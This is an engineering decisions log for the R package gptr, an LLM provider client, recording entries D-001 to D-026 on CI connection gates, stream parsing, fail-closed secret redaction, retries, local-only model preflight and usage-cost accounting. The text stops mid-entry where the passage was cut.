# Implementation decisions and deviations

Condensed on 2026-10-05 (DOC-1, conventions section 11); the full text before condensation is
`git show 2dca780:dev/DEVIATIONS.md`. Format (conventions section 11):
`## D-nnn - <plan> <title> (date)`, then Rule (numbered items keep their original numbers),
Contract-visible and Tests lines; evidence is in `dev/progress/`.

## D-001 - Process Branch and implementation authorization (2026-10-03)
- Superseded by D-013 (all work on `main`); no design change.

## D-002 - Process Isolated tooling and current environment (2026-10-03)
- Rule: missing dependencies and pinned roxygen2 install into the ignored project-local library,
  never the user's; logs record exact versions and outcomes, not the private host inventory.
  Evidence: progress/infra.md.

## D-003 - Process Public README transition before P25 (2026-10-03)
- Rule: README and GitHub About give an accurate development-status overview; examples and install
  promises track verified implementation; P25 owns the final user documentation and release
  validation.

## D-004 - Process Available implementation workflow (2026-10-03)
- Rule: the named `superpowers:*` skills are not installed; use the available subagents for
  implementation and independent review (D-013), keep actual red/green evidence and plan gates, and
  never claim an external workflow ran.

## D-005 - Process Parallel foundation tasks (2026-10-03)
- Rule: a task may run in a parallel lane once its actual interface dependencies pass (P01
  Tasks 19-21 after Task 3; P02 event catalogue, P04 Tasks 1 and 4-5, P06 Task 1 on completed
  P01/P02); tasks that materialise secrets or persist transport data wait for P03.
- Rule: each lane scopes edits and commits to its owner; full plan acceptance reruns after
  integration; no plan or milestone completes from a partial tree.

## D-006 - P01 Effective connection cleanup gate (2026-10-03)
- Rule: CI compares R's complete connection table before and after the whole suite
  (`dev/ci/check-connections.R`), with no exemptions, and fails on failed tests and on any leak; a
  deliberately leaked connection is the negative control; R CMD check keeps its own example check
  (`_R_CHECK_CONNECTIONS_LEFT_OPEN_`, read only by R CMD check), which the connections job no longer
  sets (CI-1b).
- Rule: the gate scopes `gptr.supervise = FALSE` (IC-60 check-mode supervision; processx's two
  process-wide supervisor FIFOs) and restores the caller's value, also on error.
- Contract-visible: none.
- Tests: dev/ci/test-check-connections.R (3 blocks: unchanged table, leaked-connection negative
  control, failed tests with a leak). Evidence: progress/P01.md Task 21; progress/infra.md Task
  CI-1; progress/simplicity.md CI-1a, CI-1b.

## D-007 - P04 Stream parser boundary corrections (2026-10-03)
- Rule: the SSE and NDJSON splitters signal `gptr_error_provider` on a NUL byte (R strings cannot
  hold NUL; an R limit, not an SSE rule); the message never includes the input.
- Rule: invalid `retry` fields are ignored and the last valid numeric retry wins; the contract's
  final-event flush is unchanged (contract 8.3).
- Contract-visible: none.
- Tests: test-http-sse.R: "unsupported NUL data fails without silently changing provider bytes",
  "invalid retry fields leave the last valid numeric value intact". Evidence: progress/P04.md
  Task 1.

## D-008 - P05 Independent usage-accounting component (2026-10-03)
- Rule: P05 Task 1 (`R/provider-usage.R`) was built in a parallel lane on P01 utilities only; it
  completes neither P05 nor a milestone gate.
- Rule: IC-74 (07 section 5): missing measurements and prices are unknown (`NA`), never zero; an
  explicit zero rate is a known zero cost even with unknown tokens; omitted legacy fields of a
  genuine partial observation keep `usage_new()`'s zero; a request before the first known price date
  has no price.
- Contract-visible: none.
- Tests: test-provider-usage.R: 5 IC-74 blocks (e.g. "unknown observations remain distinct from
  omitted legacy fields", "known zero local API rates do not erase unknown tokens"). Evidence:
  progress/P05.md Task 1.

## D-009 - P01 Portable copy-safety controls (2026-10-03)
- Rule: the fresh-process copy-safety harness accepts CRLF as well as LF completion markers (Windows
  child stdout).
- Rule: its negative control is `retained = big` (a second reference must force the next edit to
  copy; the plan's `str(big)` made no copy on hosted oldrel-4); the zero-copy rule for package
  fingerprint/save operations is unchanged.
- Contract-visible: none.
- Tests: test-utils-hash.R: "the copy-safety harness sees a retained alias as a copy and a plain
  edit as in place", "the copy-safety harness reads CRLF markers and still detects copies".
  Evidence: progress/P01.md plan acceptance (hosted validation).

## D-010 - P03 Streaming redaction fails closed at its bound (2026-10-03)
- Rule: an unresolved sensitive candidate above the hold-back cap (`gptr.stream_hold_max`) is never
  emitted: `redact_stream()` signals `gptr_error_redaction_limit` (numeric `limit`, generic message
  without input), discards held text and stays failed for later `push()`/`flush()`; invalid-byte
  overflow takes the same path.
- Rule: chunk/whole parity holds within the bound; overflow terminates the stream.
- Contract-visible: contract 7.3 (`redact_stream()` row and "D-010 implementation clarification")
  and the 2.2 condition table (`redaction_limit`, field `limit`) amended.
- Tests: test-auth-redact.R: "stream overflow fails closed, emits no prefix and stays failed
  (D-010)" (table of splits, derived forms, PEM, invalid bytes and flush; P03-S), "the streaming
  hold limit must be a positive finite integer". Evidence: progress/P03.md Task 3.

## D-011 - P04 Explicit transport performance acceptance (2026-10-03)
- Rule: INFRA-01 (first-delta latency, six-stream concurrency; architecture 6.18) and INFRA-23 are
  the P04 Global Constraints' existing exceptions to the five-second test guidance; no new target or
  waiver.
- Rule: run the named performance checks on a resource-healthy host with heavy validation paused and
  record measurements; a timing failure is investigated, never silently loosened or replaced by a
  callbacks-only claim; functional tests prefer event and ordering assertions.
- Rule: INFRA-23 asserts the minimum user+sys CPU of three identical runs (shared runners only add
  time); the 1 s budget is unchanged.
- Contract-visible: none.
- Tests: test-http-reactor.R INFRA-01 blocks (measured per D-016 item 1); test-http-sse.R INFRA-23
  block. Evidence: progress/P04.md Task 11, progress/infra.md Task CI-7.

## D-012 - P04 Reactor retries fail closed and honour the hint's class (2026-10-03)
- Rule: P04 Task 12 reactor retries (contract 8.1-8.2):
  1. Any `committed()` result other than exactly `FALSE` (an error, `NA`, a non-logical or longer
     vector) counts as committed: no retry, the classed condition goes to `on_fail` (a re-send could
     repeat delivered deltas or tool calls).
  2. `reactor_retry()` decides retryability with `retry_classify()`: never `auth`, `spend_cap`,
     `redirect` (IC-64), `retry_after`, `timeout_idle`, `timeout_first_byte` (INFRA-05); retried
     `overloaded`, `rate_limit`, `network`, `timeout_connect` and 408/409/429/5xx; only a retryable
     hint above `gptr.max_retry_delay` becomes class `retry_after`.
- Contract-visible: none beyond contract 2.2/8.2: `timeout_*` keep parent `gptr_error_timeout`,
  others `gptr_error_provider`; `status` is an integer; the request id comes from the attempt's 2xx
  head. No section amended.
- Tests: test-http-retry.R: "a malformed committed result fails closed without retrying", "stream
  retry hints validate delays and preserve nonretryable classes", "stream retry hints keep their
  class, the integer status and the server's request id". Evidence: progress/P04.md Task 12.

## D-013 - Process Claude subagent workflow replaces the Astra/Luna lanes (2026-10-03)
- Rule: all work is on `main` (no feature branch or PR), pushed periodically so hosted CI supplies
  cross-platform evidence.
- Rule: per task, a Claude implementer (actual red, code, green, scoped lint, evidence in
  progress/Pxx.md), an independent reviewer that reruns tests and lint, a fixer (at most two
  re-review rounds), then one commit of the task's files with the plan's message; no gate is
  weakened.

## D-014 - P05 IC-74 discovery and preflight choices (Task 8) (2026-10-03)
- Rule: `model_prepare()`, `provider_preflight()` and discovery (IC-74, 07 sections 2, 2.1, 5;
  consumed by P08, P13):
  1. Local-only refusals (non-loopback endpoint, cloud selector, remote markers, evidence without
     local execution) signal `gptr_error_untrusted` (`what`, `path` = model ref, `origin`); missing
     or stale evidence, a missing capability, a model-level type/api mismatch or an old server
     signal `gptr_error_not_available` (`member` = ref, `provided_by`).
  2. Native discovery is refused before any request to a non-loopback endpoint unless the protected
     safety record sets `ollama_local_only = FALSE`; `gptr_models()` has no safety argument, so its
     Ollama refresh is loopback-only.
  3. Generic `discover()` results (LM Studio, llama.cpp, vLLM) are descriptive only: no tools,
     vision or locality.
  4. `model_default("system1")`: the setting, then the TypeSafe key, then a native classifier whose
     current private evidence passes the default local-only preflight (07 section 5), skipping
     providers disabled in settings; it never discovers.
  5. `provider_preflight()` returns the model narrowed to the evidence (tools, reasoning, image
     input, context) with its digest, server version and locality, and a zero metered price when
     evidence establishes local execution (bare `ollama/clef-flash` prices like its `:latest`); a
     record whose digest or server version differs from current evidence is refused.
- Contract-visible: `gptr_models(provider = "ollama", refresh = TRUE)` can also signal
  `gptr_error_untrusted` and `gptr_error_not_available` besides contract 6.2's
  `invalid_argument`/`network`; no section amended.
- Tests: test-catalog-models.R IC-74 blocks (e.g. "preflight checks evidence: locality, decision
  capability and server version", "only the protected safety record relaxes local-only; settings and
  models cannot", "model_prepare() discovers only missing or stale evidence and fails before
  egress", "model_default('system1') uses a verified local classifier without discovering", "a bare
  catalog name prepared through its :latest evidence costs nothing locally"). Evidence:
  progress/P05.md Task 8.

## D-015 - P05 IC-74 usage rows: unknown cost and tier stay NA; validated rows (2026-10-03)
- Rule: `usage_row()`, `usage_log_append()` (IC-74, 07 section 5; consumed by P06, P13, P20):
  1. On the `api`, `system-one` and `emulated` routes cost comes only from the dated price tier in
     force (`usage_cost()`) of the record after the same pure `provider_preflight()` the request
     ran; an unresolved model or a request before the first price is `NA`; an explicit zero rate is
     a known zero (a bare local Ollama name with current `:latest` local evidence costs 0; a refused
     preflight keeps catalog prices).
  2. `tier` is `NA` when no price tier applies.
  3. `plan-cli` cost is the CLI's reported `cost$total` (zero kept); missing or `estimated = TRUE`
     is `NA`; P20 adapters pass `cost = NULL` when the CLI reported usage but no `total_cost_usd`
     (done: D-098, D-104, D-106).
  4. `usage_row()` refuses non-scalar or invalid `session`, `agent`, `parent_id`, `started`,
     `seconds`, `multiplier` and message fields (`gptr_error_invalid_argument`);
     `usage_log_append()` validates contract 4.3 column types before the log changes; an `NA`
     `parent_id` records no parent (P13's System 1 rows of a child session); the item's
     `usage_rollup()` rules are superseded by D-140 (the helper is gone; P06's `usage_add()` rolls
     usage up, IC-66).
- Contract-visible: contract 4.3 usage rows carry `NA` cost and `NA` tier when unpriced; no section
  amended.
- Tests: test-provider-usage.R: Task 9 blocks (e.g. "plan CLI missing cost is unknown while supplied
  zero remains known", "usage log validates rows before mutation and returns independent copies",
  "usage row scalar fields cannot recycle into multiple accounting rows"); test-catalog-models.R:
  "usage rows price a bare local model through the same evidence (P05 Task 9)". Evidence:
  progress/P05.md Task 9.

## D-016 - CI Hosted CI corrections: INFRA-01 clock, service test isolation, old Windows R (2026-10-03)
- Rule: CI Task CI-1; every contract, architecture and decomposition target and threshold stays, no
  product change:
  1. INFRA-01 is measured on the mock's clock: `fixtures/mock_server.R` with `log_writes = TRUE`
     logs each piece's write time and SSE event, returned by `local_mock_server()` as `writes()`;
     every delta's latency (arrival minus write) < 0.35 s; every gap `0.25 + diff(latency)` < 0.35
     s; six streams end within 1.10 * 9 * 0.25 = 2.475 s of the first request (wall measure in D-063
     item 2); a latency below -0.05 s fails.
  2. P01's "ext_service_set() registers and replaces services" (test-aaa-state.R) mocks
     `service_builtin_active()` to `TRUE`; the product rule stays the plan's (contract 7.0 assigns
     `the$builtins` to P02).
  3. Windows R before 4.5.0 (oldrel-4) runs R CMD check with
     `_R_CHECK_THINGS_IN_OTHER_DIRS_ = false` (no `file.info()` owner columns); every check job
     fails without a `Status:` line in `00check.log`; every job has a time limit (R-devel 120 min);
     the connection gate runs the whole suite, then fails on failed tests and any leak (D-006).
- Contract-visible: `local_mock_server()` returns `writes()` beyond contract 12.2's member list
  (test helper); no section amended.
- Tests: test-http-reactor.R: "INFRA-01 measurements catch late, stalled, batched and serialised
  delivery", "INFRA-01: deltas reach the callback as the mock writes them", "INFRA-01: six streams
  of 1.00-2.25 s finish within 10% of the slowest"; test-aaa-state.R (item 2). Evidence:
  progress/infra.md Task CI-1 (hosted runs 37169255693 on `8e8d8e0`, 37170545611 on `a2ba302`).
- Open: CI-1's hosted macOS gap failure is unexplained (it passed in CI-3's runs); the failure
  message prints every latency, gap and the mock's own lateness (D-011).

## D-017 - P05 IC-74 request preflight and decision-only refusal in provider_stream() (2026-10-03)
- Rule: `provider_stream()` (contract 8.4; IC-74, 07 section 2.1; consumed by P06, P07, P08, P13):
  1. It calls `provider_preflight(model, provider, safety)` after the adapter/provider/`enabled`
     checks and before credential lookup and `build()`; adapter and normaliser get the checked
     model; a refusal (`gptr_error_not_available` or `gptr_error_untrusted`, D-014) is signalled
     before anything starts.
  2. Safety is read from the run's frozen `run$opts$safety` (contract 7.6, IC-53) and `opts$safety`,
     field `ollama_local_only` only; records only tighten (local-only unless every present record
     says `FALSE`); a given run's snapshot is authoritative and a run without one, or no record,
     means local-only, so `opts$safety` relaxes only for a caller with no run object; a malformed
     record is `gptr_error_invalid_argument`; P06/P08 build the run's value from human settings only
     (done: D-091, D-114).
  3. A `type = "classifier"` model is refused first (`gptr_error_not_available`, `member` = model
     ref, `provided_by = "a conversational model"`), as is an adapter without its transport's stream
     functions (`member` = the api); System One requests use `s1_request()` (contract 8.1).
  4. `stream_driver()` maps `http_sse`/`http_ndjson`/`http_json` to the HTTP driver, plus
     `inprocess` and `process_jsonl` (Task 11); a transport without a driver is refused before
     anything starts (`not_available`, `member` = the transport).
- Contract-visible: `provider_stream()` signals `gptr_error_not_available`/`gptr_error_untrusted` as
  above before any I/O; no section amended.
- Tests: test-provider-registry.R: "a decision-only model never streams as a conversation (IC-74)",
  "the checked model of the request preflight reaches the adapter (IC-74)", "an Ollama chat model
  fails before egress unless locality is established (IC-74)". Evidence: progress/P05.md Task 10.

## D-018 - P05 process_jsonl turns the glue ends drop their child; send only to the open turn (2026-10-03)
- Rule: P05 Task 11 transports (contract 8.4; consumed by P06, P20):
  1. A turn the glue ends (abort; local failure: normaliser error, retry hint, write failure after
     spawn; a run settled while the turn was open) forgets (`opts$state$process = NULL`) and kills
     its child, so the next turn's adapter returns `start`; a turn ended by the normaliser
     (`done`/`error`) or the child's exit keeps it; every released child (these turns, a child a new
     `start` replaces, the job row's `stop()`) goes through `stream_process_kill(p, watch, job)`:
     P04 `reactor_cancel()` of the watcher, then `kill_all()`, job row removed at once (a child
     without a watcher is killed directly); `kill_all()` never runs under a living watcher (processx
     3.9.0 closes the pipes: no exit report, busy polling); the row's `stop()` reports the exit to
     the last turn at the next pump iteration; P20's `pcli_stop_child()` uses
     `stream_process_kill()` (done: D-098 item 1).
  2. `opts$send()` writes only to the open turn's own child; a finished turn's `send()` writes
     nothing.
  3. `inprocess` streams let go of a settled run without `done` (as `stream_watch()`, INFRA-15); a
     malformed generator step ends the stream with one `error` event.
  4. `provider_stream()` returns the `process_jsonl` watch task id (04 section 8.4 step 5), which
     P06's `run_abort()`/`run_settle()` cancel; each line and the exit first apply `stream_over()`
     (aborted turn ends `aborted`, a settled run's turn is let go without `done`) and drop the
     child, never reaching the normaliser; a still-open turn is let go before the next turn's
     `build()`, which then returns `start`; P05 owns `opts$state` fields `process`, `job`, `watch`,
     `route`, `route_exit`, `stream_turn`; P20's interrupt wait tests the child itself
     (`p$is_alive()`), not an exit report.
- Contract-visible: none.
- Tests: test-provider-registry.R: 10 process_jsonl/inprocess blocks (e.g. "an aborted process_jsonl
  turn forgets and kills its child", "a process_jsonl turn whose watch was cancelled ends at its
  child's next line or exit", "stopping a child's job row cancels its watcher; the open turn hears
  the exit later", "a real child whose turn the glue ends leaves no watcher and no job row").
  Evidence: progress/P05.md Task 11.

## D-019 - CI Windows processes: CRLF output, asynchronous kills, blocking child stdin (2026-10-03)
- Rule: CI Task CI-2; contract 7.4 and IC-60 otherwise unchanged:
  1. `line_reader()` strips one trailing CR; `proc_run()` returns stdout/stderr as written, CRLF
     included (P22's `bridge_decode()` expects it); `proc_run(echo = TRUE)` shows CRLF as LF before
     redaction; `secret_variants()` adds the value with CRLF turned into LF to architecture 6.5's
     forms, kept whenever the value itself reaches `gptr.redact_min_chars`; CRLF fixtures write a
     bare LF on Windows and bytes, not escapes.
  2. Tree-marker tests require the marked processes to be the child and its descendants only: hosted
     Windows lists a second marked descendant of one `Rscript.exe` child. It is not `Rterm.exe`,
     since `Rscript.exe` runs R in its own process (R's `src/unix/Rscript.c` calls `AppMain()` under
     `_WIN32`; corrected by P27); probably the child's `conhost.exe` (unverified).
  3. `proc_cleanup_record()` (the sweep and `kill_all()`) waits at most 2 s for signalled processes
     to stop running (Windows `TerminateProcess()` is asynchronous), never on an unknown state or a
     failed kill (`ps_kill()` per-handle results).
  4. The reused-PID boundary test collects a synthetic processx-style finalizer and fails only on a
     signalled gptr marker.
  5. Open (P04 maintainer decision): processx writes child stdin with a blocking `WriteFile()` on
     Windows, so IC-60's non-blocking `write_all()` holds only on Unix; the 4 MB echo and no-reader
     stdin-timeout tests skip there (`skip_if_blocking_stdin()`); P18, P19, P20 and P22 children
     with large stdin on Windows are affected until decided. Status 2026-10-19: superseded by the
     owned Windows stdin writer (`90b16cb`, `f70cb7d`): `reactor_drain_child()` hands queued
     `write_all()` bytes to `proc_writer_drain()`, which publishes 65536-byte mailbox chunks to a
     writer child, so the parent never blocks in `WriteFile()`; `skip_if_blocking_stdin()` is gone.
     The 4 MB echo, `test-proc-windows-backpressure.R` and the CLI adapters' 200 KB stdin tests
     (P27, D-101, D-106) pass on hosted Windows (R-CMD-check run 39217189384, release and oldrel-4;
     optional run 39235001873). Unverified on Windows: claude control responses over one chunk
     (D-104) and real CLI binaries.
- Rule: `dev/ci/test-by-file.R` streams the offline suite file by file to name the file a hung run
  is in (run on demand; the Windows release job ran it before R CMD check until CI-19, when the
  suite outgrew its 30 min).
- Contract-visible: `proc_run(echo = TRUE)` redacts CRLF output as LF; architecture 6.5's derived
  forms gain the CRLF-to-LF form; no section amended.
- Tests: test-proc-spawn.R: "line readers end lines at CRLF as a Windows child writes them, across
  reads" and 3 "proc_run echo ... CRLF" blocks; test-proc-supervise.R: "boundary: orphan cleanup
  waits for a kill that completes asynchronously", "boundary: a kill counts as signalled only for
  the handles ps_kill() reached", "boundary: stale process cleanup cannot release or kill a reused
  PID record". Evidence: progress/infra.md Task CI-2 (hosted Windows release runs on `55ec31d` and
  `8e8d8e0`: 8 failures, a 68-minute hang).

## D-020 - P05 gptr_providers(): IC-74 egress and default model, one-attempt probe, row-local failures (2026-10-03)
- Rule: `gptr_providers()` (contract 6.2, 10.2 row 1; IC-74, 07 sections 2.1, 5; consumed by P08,
  P13, P20):
  1. `egress` is `ack` for an offline provider, a `local` provider whose effective base URL
     (`catalog_endpoint()`) is loopback, or when settings `egress.<id>` is `"ack"`; P08's egress
     check applies the same effective-origin rule (done: D-099).
  2. A classifier model is never the default of a chat or CLI provider, and a classifier provider
     shows only classifier models; Ollama's default is `NA` with the shipped snapshot.
  3. `check = TRUE` probes once:
     `catalog_http_request(<base>/models, "GET", list(), NULL, timeout = 2, attempts = 1L, max_bytes = 65536)`,
     only for `ready`/`no key` rows of HTTP providers; any HTTP status, also with an oversized body,
     proves reachability.
  4. Failures stay in their row: a credential failure other than `gptr_error_no_key` or unappliable
     settings (e.g. invalid `providers.<id>.headers`) show `error`; an HTTP provider without a base
     URL shows `no base url`, a malformed one `invalid base url` (both modes, never probed);
     `inprocess`/`process_jsonl` keep their `check = FALSE` status; a `status()` result without
     `status` maps `available` (`TRUE` ready, `FALSE` unavailable, else unknown; plan ambiguity 18);
     a `package_version` shows as text.
  5. The listing binds nothing: `provider_credential(p, register = FALSE)` only fingerprints
     environment or plain stored values (P03's 6 hex), a value the vault binds elsewhere counts as
     absent, no `secret_registered` event; vLLM's optional key is looked up through its
     `gptr_optional_auth` attribute; plugin `auth` functions are still called; residual: P03's
     `auth_store_get()` still registers stored fields unbound when it reads them (its contract; no
     origin binding).
- Contract-visible: `status` values `error`, `no base url`, `invalid base url`; `egress` follows the
  effective endpoint (contract 6.2 does not enumerate them; no section amended).
- Tests: test-provider-registry.R gptr_providers() blocks (e.g. "a local provider needs no egress
  acknowledgement only at a loopback endpoint (IC-74)", "base URL statuses and the probe follow the
  provider's transport (contract 6.2)", "gptr_providers() neither registers nor binds an environment
  credential", "invalid settings for one provider mark its row, never the listing"). Evidence:
  progress/P05.md Task 12 (entry first committed in `90a43f5`).

## D-021 - P06 IC-74 usage frames: missing usage stays NA, unknown counts print "unknown" (2026-10-03)
- Rule: P06 Task 2 usage frames (IC-74, 07 section 5; consumed by P06 Tasks 4, 10, 11, 13 and P18):
  1. `usage_conform(row)` fills every missing column, tokens and cost included, with the typed NA of
     P05's `usage_empty()`; known zeros stay; P05 `usage_row()` rows pass unchanged.
  2. `usage_totals()` sums without `na.rm` (one unknown makes the total unknown); `format_count()`
     returns `"unknown"` for NA and picks the unit from the printed value (999.7 -> `"1.0k"`, 999999
     -> `"1.0M"`).
  3. A bare logical `NA` becomes its typed NA; the refusals of malformed rows are withdrawn (D-154).
- Rule: printed usage shows an unknown cost as unknown, never `$NA` (`format_cost()`, D-024).
- Contract-visible: none.
- Tests: test-session-budget.R: "usage_conform() keeps missing usage unknown and known zeros known
  (IC-74)", "usage_totals() makes a sum with an unknown value unknown (IC-74)", "format_count()
  prints an unknown count as unknown and rounds across units". Evidence: progress/P06.md Task 2.

## D-022 - P12 IC-74 usage in the normaliser core; contract-typed stop reasons and errors (2026-10-03)
- Rule: shared normaliser core `R/provider-anthropic.R` (consumed by every P12 adapter, P20's
  `anthropic_normaliser()` reuse and P06 usage rows):
  1. A stream that reported no usage gives counters, total and cost `NA` (P05 `usage_as(NULL)`); a
     reported value that is not a nonnegative number is `NA`; a field left out of a reported usage
     keeps P05's legacy zero; reported usage merges cumulatively (`adp_usage_set()`): a JSON null
     keeps the earlier value and is `NA` only when nothing was reported before, `cache_creation`
     split fields included.
  2. The message cost always comes from `usage_cost()` with the model's dated prices: unpriced or a
     refused price table gives `NA`, a declared zero rate a known zero; on `plan-cli` P20 sets cost
     from the CLI's `total_cost_usd` (D-015 item 3).
  3. A non-string Anthropic `stop_reason` or error `type` maps to `error`/`provider` (no positional
     `switch()`); `raw_stop_reason` is stored as text (04 section 4.2: chr(1)).
  4. When the transport's `retry(info)` refuses at once and calls `fail()` from inside it, `push()`
     returns `TRUE` (04 section 8.1).
  5. A bare `cache_creation_input_tokens` total in `message_delta` updates the split
     (`anthropic_cache_total()`): a split that sums to it is kept, else known 1-hour writes stay and
     the rest are 5-minute; with no split ever reported every write is 5-minute; `usage.iterations`
     is not used.
- Contract-visible: none (applies contract 4.2, 4.3, 8.1); no section amended.
- Tests: test-provider-anthropic.R: "unreported usage stays unknown and cost needs price evidence
  (IC-74)", "push() reports the stream complete when the transport refuses a retry at once",
  "non-string error types and stop reasons are never matched by position (04 4.2)", "a reported null
  usage field is unknown; an omitted one keeps P05's zero (IC-74)", "a bare cache total in
  message_delta keeps the 5-minute/1-hour split (07 3.14)", "a null in message_delta keeps the value
  reported before it (cumulative, IC-74)". Evidence: progress/P12.md Task 1.

## D-023 - P12 Request headers from the resolved provider record, merged by name; no thinking without budget room (2026-10-03)
- Rule: P12 Task 2 request builder (`R/provider-anthropic.R`):
  1. `adp_provider_headers(model, opts = NULL)` uses the record `provider_stream()` resolved
     (`opts$provider`, session first, settings applied; 04 section 10.1, P05 ambiguity 13) when the
     model's provider is its id, name or alias, else the session's own record (`opts$session`), then
     global `provider_get()`; Tasks 5, 7 and 9 pass `opts`.
  2. A budget-thinking model whose `max_tokens` (capped by `max_output`) is at most 1024 sends no
     `thinking` and no interleaved-thinking beta and keeps the requested `max_tokens`; above 1024
     the plan's clamp applies (1024 <= `budget_tokens` < `max_tokens`).
  3. `adp_merge_headers(base, extra, lists, auth)` merges by case-insensitive name: adapter headers
     win (a record never changes wire format or credential); `lists` names (Anthropic
     `anthropic-beta`) join tokens, the adapter's first, each once; while the adapter sends a
     credential, record headers named in `auth` (Anthropic `x-api-key`, `authorization`) are
     dropped, else sent as given; of two record headers with one name the last wins; Tasks 5, 7, 9
     pass `auth` = Chat Completions `c("authorization", "api-key")`, Responses `"authorization"`,
     Gemini `"x-goog-api-key"`.
  4. An image-only tool result for a model without image input carries only the omission note; "(see
     attached image)" leads only when an image block is attached.
- Contract-visible: none (applies contract 10.1, 10.2 row 1); no section amended.
- Tests: test-provider-anthropic.R: "provider headers come from the record provider_stream()
  resolved (04 10.1, 10.2)", "provider headers never repeat an adapter header: betas join, the
  adapter's win", "a budget model without room for the minimum budget sends no thinking (07 2.6)",
  "an image-only tool result for a text-only model carries only the omission note"; per-adapter
  blocks in test-provider-openai-completions.R, test-provider-openai-responses.R,
  test-provider-google.R. Evidence: progress/P12.md Task 2.

## D-024 - P06 IC-74 usage roll-up: request ids are required, an unknown cache read stays unknown (2026-10-03)
- Rule: P06 Task 4 (IC-74, 07 section 5; consumed by P06 Tasks 10, 11, 13, P18, P19):
  1. `usage_add(s, row)` refuses a row whose `request_id` is `NA` (`gptr_error_invalid_argument`,
     `arg = "row$request_id"`) before any session change; `session_usage_rows()` de-duplicates by
     request id.
  2. `ledger_mark_cached(s, request_id, cache_read)` with `cache_read = NA` sets that request's
     `cached` flags to `NA`; a known zero leaves them `FALSE`; a positive read marks the leading
     components; a fully unreported usage reaches the ledger as Task 10's estimate (`cache_read` 0).
- Rule: the session footer prints `unknown tokens`/`unknown cost` (`format_cost()`), never `$NA` or
  zero; `s$cost` is `NA` when any request's cost is unknown.
- Contract-visible: `s$cost` may be `NA` and the footer prints `unknown tokens`/`unknown cost`
  (contract 5.1); no section amended.
- Tests: test-session-budget.R: "usage_add() refuses a row without a request id, the de-duplication
  key", "ledger_mark_cached() leaves the cache unknown when the cache read is unknown (IC-74)",
  "format_cost() prints dollars, and an unknown cost as unknown (IC-74)", "an unknown cost or token
  count rolls up to the ancestors as unknown (IC-74)"; test-session-object.R: "unknown usage prints
  as unknown, never as zero (IC-74)". Evidence: progress/P06.md Task 4.

## D-025 - P06 IC-74 budgets compare the known usage; an unknown cost cannot reach a budget (2026-10-04)
- Rule: P06 Task 5 budgets (IC-74, 07 section 5; IC-66; consumed by P06 Task 10, P19 shared pools,
  P20 `--max-budget-usd`):
  1. `run_used(run)` sums each token column and the cost on its own with `na.rm = TRUE`; `turns`
     counts every request; the `used` of `budget_check()`, `budget_near`, `budget_exceeded` and the
     `gptr.budget` entry is a lower bound when usage is unknown, never a claim that it was zero
     (session totals stay `NA`, D-021, D-024).
  2. The cost budget cannot be enforced for unpriced requests; the token budget (default 2,000,000
     per top-level call, IC-66), which Task 10 always feeds known or estimated tokens (D-024
     item 2), still caps them; fail-closed was rejected (every unpriced cloud model would stop after
     one request under the default 5 USD); a maintainer who prefers it changes only
     `run_used()`/`budget_check()`.
  3. `budget_check(s, estimate)` refuses an estimate that is not one nonnegative number
     (`gptr_error_invalid_argument`, `arg = "estimate"`); Task 10 passes `req$tokens_est %||% 0`.
- Contract-visible: `used` in the `budget_near`/`budget_exceeded` events (contract 10.4) and the
  `gptr.budget` session entry (contract 4.6) is a lower bound when usage is unknown; no section
  amended.
- Tests: test-session-budget.R: "an unknown cost neither reaches nor counts toward a cost budget
  (IC-74, D-025)", "a token budget counts the known tokens of a row with an unknown column (IC-74)",
  "budget_check() refuses an estimate that is not a nonnegative number". Evidence: progress/P06.md
  Task 5.
- Amended by D-251 (sessions-10): a cost limit the call sets itself informs once that it is not
  enforced when a request of unknown cost meets it (`gptr_message_budget_unpriced`); item 2 is
  unchanged.

## D-026 - P12 check_adapter(): no normaliser condition escapes, http_json goldens skipped, classifier replay (2026-10-04)
- Rule: `check_adapter()` (`R/provider-anthropic.R`, the `check.adapter` service behind
  `gptr_check()`, contract 6.7/7.12), stream adapters (P12 Task 3):
  1. A normaliser warning or message fails the case as an error does (04 section 8.1):
     `adp_check_replay()` wraps `adp_replay()` (unchanged) in exiting `warning`/`message` handlers,
     so nothing reaches the caller, also for `signalCondition()`; in the whole replay it fails
     `adapter.<case>.no_condition` and the case's other rows are not produced; only in a chunked
     replay it fails `.chunk_invariance`.
  2. `http_json` fixtures exclude `<case>.events.json`, `<case>.message.json` and `model.json` (no
     P12 adapter uses `http_json`; built-in results unchanged).
  3. A failing `build()` is named in `adapter.tool_choice`; `adapter.replay` passes with "nothing to
     replay: no stream normaliser (inprocess or classifier adapter)"; `adapter` must be a list and
     `fixtures` NULL or one string, else `gptr_error_invalid_argument`.
- Rule: classifier adapters (FIX-6, 2026-10-05; IC-74 P12 row of 07 section 6; owned by
  `check_adapter()`, since P02's `ext-check.R` is L0); cited as the closing section's items;
  items 1-2 and the fixture paths are superseded by D-143:
  1. An adapter with `classify` replays each case of `fixtures/classifier/<api>/` (or `fixtures`)
     once through `classify$parse(model, status, headers, body, questions)`, or
     `classify$run(model, state, questions, opts)` when inprocess; model
     `adp_fixture_model(api, dir, type = "classifier")` with `model.json` over it.
  2. `<case>.json` holds `questions`, `state`, `status` (default 200), `headers`, `body` (a JSON
     string is the body text byte for byte, else compact JSON); one golden: `<case>.answers.json`
     (canonical answers by id in question order, probabilities and legends in request order, unknown
     `null`) or `<case>.error.json` (`{"class", "status"}`); optional `<case>.usage.json`
     (`{"input", "output"}`, `null` = unreported, stays NA), present for every answered built-in
     case.
  3. Rows per case: `.no_condition` (an error, warning or message fails the case; exiting handlers
     as item 1 of the first list; only an inprocess `run()`'s `gptr_message` notice (contract 1.5,
     IC-19) is muffled through `muffleMessage` and noted, and once slots set during the replay are
     cleared; a wire `parse()` stays silent), `.result`
     (`list(answers, usage = list(input, output), model_version = chr(1))` or an unsignalled
     `gptr_error_s1`; each count NA or one nonnegative finite number), `.golden_usage`, `.canonical`
     (`s1_check_answers()` returns the answers unchanged), `.golden_answers` (order-sensitive) or
     `.typed_error` (class and status); `.fixture` instead for an unreadable case file.
  4. A wire classifier without cases fails `adapter.fixtures` (IC-74 overrides the plan's passing
     `classify`-only `http_json` assertion); an inprocess classifier without a fixture directory
     keeps `adapter.replay` ("nothing to replay") and fails `adapter.fixtures` when given fixtures
     with no case.
  5. The canonical-answer validator moved unchanged from `s1-client.R` (L4) to the end of
     `s1-types.R` (L1): `s1_types`, `s1_round_tol`, `s1_condition()`, `s1_num()`, `s1_unit()`,
     `s1_option_keys()`, `s1_answer_probs()`, `s1_parse_choice()`, `s1_parse_score()`,
     `s1_check_answers()`, `s1_check_answer()`, `s1_check_probs()`.
- Contract-visible: the `check.adapter` rows, note and `gptr_error_invalid_argument` above; no new
